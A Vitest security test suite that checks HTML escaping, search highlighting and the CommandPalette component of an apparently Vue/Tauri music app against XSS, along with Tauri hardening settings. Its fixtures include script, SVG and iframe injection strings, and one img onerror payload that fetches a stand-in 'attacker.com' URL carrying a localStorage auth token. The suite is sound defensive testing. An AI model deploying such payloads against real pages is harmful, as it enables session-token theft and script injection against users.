/**
 * Security Test Suite: TASK-89 / SEC-005
 * Validates HTML sanitization, XSS mitigation in search/command palettes,
 * and strict disabling of withGlobalTauri in Tauri configuration.
 */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import { mount, flushPromises } from '@vue/test-utils'
import fs from 'node:fs'
import path from 'node:path'
import { escapeHtml, escapeRegex, escapeRegExp, highlightMatch } from '@/utils/sanitize'
import CommandPalette from '@/components/CommandPalette.vue'
import * as libraryApi from '@/api/library'

vi.mock('vue-router', () => ({
  useRouter: () => ({
    push: vi.fn(),
  }),
}))

vi.mock('@/api/library', () => ({
  searchTracks: vi.fn(),
}))

describe('TASK-89 / SEC-005: Security Sanitization & Tauri Hardening', () => {
  describe('1. HTML Entity Escaping (escapeHtml)', () => {
    const escapeCases: Array<{
      name: string
      payload: string
      assert: (escaped: string) => void
    }> = [
      {
        name: 'malicious <script> tags and executable scripts',
        payload: "<script>alert('XSS')</script>",
        assert: (escaped) => {
          expect(escaped).toBe('&lt;script&gt;alert(&#39;XSS&#39;)&lt;/script&gt;')
          expect(escaped).not.toContain('<script>')
          expect(escaped).not.toContain('</script>')
        },
      },
      {
        name: '<img> with onerror payloads by escaping tag delimiters into entities',
        payload: '<img src="invalid" onerror="fetch(\'https://attacker.com/steal?token=\' + localStorage.getItem(\'auth\'))">',
        assert: (escaped) => {
          expect(escaped).not.toContain('<img')
          expect(escaped).toContain('&lt;img')
          expect(escaped).toContain('&quot;')
          expect(escaped).toContain('&#39;')
        },
      },
      {
        name: 'dangerous HTML attributes and control characters (&, <, >, ", \')',
        payload: '<div class="alert" data-val=\'test\' & "quotes">',
        assert: (escaped) => {
          expect(escaped).toBe('&lt;div class=&quot;alert&quot; data-val=&#39;test&#39; &amp; &quot;quotes&quot;&gt;')
          expect(escaped).not.toContain('<')
          expect(escaped).not.toContain('>')
          expect(escaped).not.toContain('"')
          expect(escaped).not.toContain("'")
        },
      },
      {
        name: 'SVG vector injections',
        payload: '<svg onload="alert(document.domain)">',
        assert: (escaped) => {
          expect(escaped).toBe('&lt;svg onload=&quot;alert(document.domain)&quot;&gt;')
        },
      },
      {
        name: 'iframe vector injections',
        payload: '<iframe src="javascript:alert(1)"></iframe>',
        assert: (escaped) => {
          expect(escaped).toBe('&lt;iframe src=&quot;javascript:alert(1)&quot;&gt;&lt;/iframe&gt;')
        },
      },
    ]

    it.each(escapeCases)('neutralizes $name', ({ payload, assert }) => {
      assert(escapeHtml(payload))
    })
  })

  describe('2. Safe Search Highlighting (highlightMatch)', () => {
    it('wraps matching text in <mark> without unescaping malicious HTML in source text', () => {
      const maliciousTitle = '<img src=x onerror=alert(1)> Bohemian Rhapsody'
      const highlighted = highlightMatch(maliciousTitle, 'Bohemian')

      // Must escape dangerous tags
      expect(highlighted).toContain('&lt;img src=x onerror=alert(1)&gt;')
      expect(highlighted).not.toMatch(/<img\s+src=x/i)

      // Must safely wrap match in mark tag
      expect(highlighted).toContain('<mark class="bg-yellow-200 dark:bg-yellow-500/30 rounded px-0.5">Bohemian</mark>')
    })

    it('prevents HTML injection through the search query itself', () => {
      const title = 'Normal Song Title'
      const maliciousQuery = '<script>alert(1)</script>'
      const highlighted = highlightMatch(title, maliciousQuery)

      expect(highlighted).not.toContain('<script>')
      expect(highlighted).not.toContain('</script>')
      expect(highlighted).toBe('Normal Song Title')
    })

    it('handles regex special metacharacters without throwing SyntaxError or ReDoS', () => {
      const text = 'Track [Special Edition] (feat. Artist) + Bonus & More \\ C:\\'
      const dangerousQueries = ['[', ']', '*', '+', '(', ')', '?', '\\', '^', '$', '{', '}', '|', '[a-z', '.*']

      // '[' is a literal, not a character class: no match, no <mark>, text intact.
      expect(highlightMatch('Track Special Edition', '[')).toBe('Track Special Edition')

      for (const q of dangerousQueries) {
        expect(() => highlightMatch(text, q)).not.toThrow()
        const res = highlightMatch(text, q)
        expect(typeof res).toBe('string')
      }
    })
  })

  describe('3. Component XSS Neutralization (CommandPalette)', () => {
    beforeEach(() => {
      vi.clearAllMocks()
      document.body.innerHTML = ''
    })

    afterEach(() => {
      document.body.innerHTML = ''
    })

    it('CommandPalette: renders escaped HTML when search results contain malicious track titles', async () => {
      const maliciousTrack = {
        id: 99,
        title: '<img src=x onerror=alert("XSS_CMD_PALETTE")>Cyberpunk',
        artist: '<script>alert(2)</script>',
        album: 'Attack Vector',
        duration_secs: 200,
        service: 'qobuz',
        quality: 'Hi-Res',
      }

      vi.mocked(libraryApi.searchTracks).mockResolvedValue({
        tracks: [maliciousTrack as any],
        total: 1,
        offset: 0,
        limit: 10,
        has_more: false,
      })

      const wrapper = mount(CommandPalette, {
        attachTo: document.body,
      })

      wrapper.vm.open()
      await flushPromises()

      const input = document.body.querySelector('input')
      expect(input).not.toBeNull()
      vi.useFakeTimers()
      try {
        input!.value = 'Cyberpunk'
        input!.dispatchEvent(new Event('input'))
        // Advance the debounce window without waiting in real time.
        await vi.advanceTimersByTimeAsync(350)
      } finally {
        vi.useRealTimers()
      }
      await flushPromises()

      const html = document.body.innerHTML
      // Verify no executable image or script tags exist in DOM
      expect(document.body.querySelectorAll('img').length).toBe(0)
      expect(document.body.querySelectorAll('script').length).toBe(0)
      expect(html).not.toMatch(/<img\s+src=x/i)
      expect(html).not.toContain('<script>')
      // Verify entities are safely rendered as text content, not executable tags
      expect(html).toContain('&lt;img src=x onerror=alert')
      const mark = document.body.querySelector('mark')
      expect(mark?.textContent).toBe('Cyberpunk')
      expect(mark?.className).toContain('bg-accent-tint')

      wrapper.unmount()
    })

    // G-05: el test XSS de HelpPanel se elimina junto con el componente.
    // El de CommandPalette sigue aquí: continúa siendo una superficie HTML.
  })

  describe('4. Tauri Configuration Hardening (SEC-005 / tauri.conf.json)', () => {
    const tauriConfPath = path.resolve(__dirname, '../../../../src-tauri/tauri.conf.json')

    it('strictly disables withGlobalTauri to prevent window.__TAURI__ exposure and RCE', () => {
      expect(fs.existsSync(tauriConfPath)).toBe(true)
      const content = fs.readFileSync(tauriConfPath, 'utf-8')
      const config = JSON.parse(content)

      // Strict check: withGlobalTauri must be explicitly false
      expect(config.app).toBeDefined()
      expect(config.app.withGlobalTauri).toBe(false)
    })

    it('enforces robust Content Security Policy in tauri.conf.json', () => {
      const content = fs.readFileSync(tauriConfPath, 'utf-8')
      const config = JSON.parse(content)

      const csp = config.app?.security?.csp
      expect(csp).toBeDefined()
      expect(csp).toContain("default-src 'self'")
      expect(csp).toContain("object-src 'none'")
      expect(csp).toContain("base-uri 'self'")
    })
  })
})
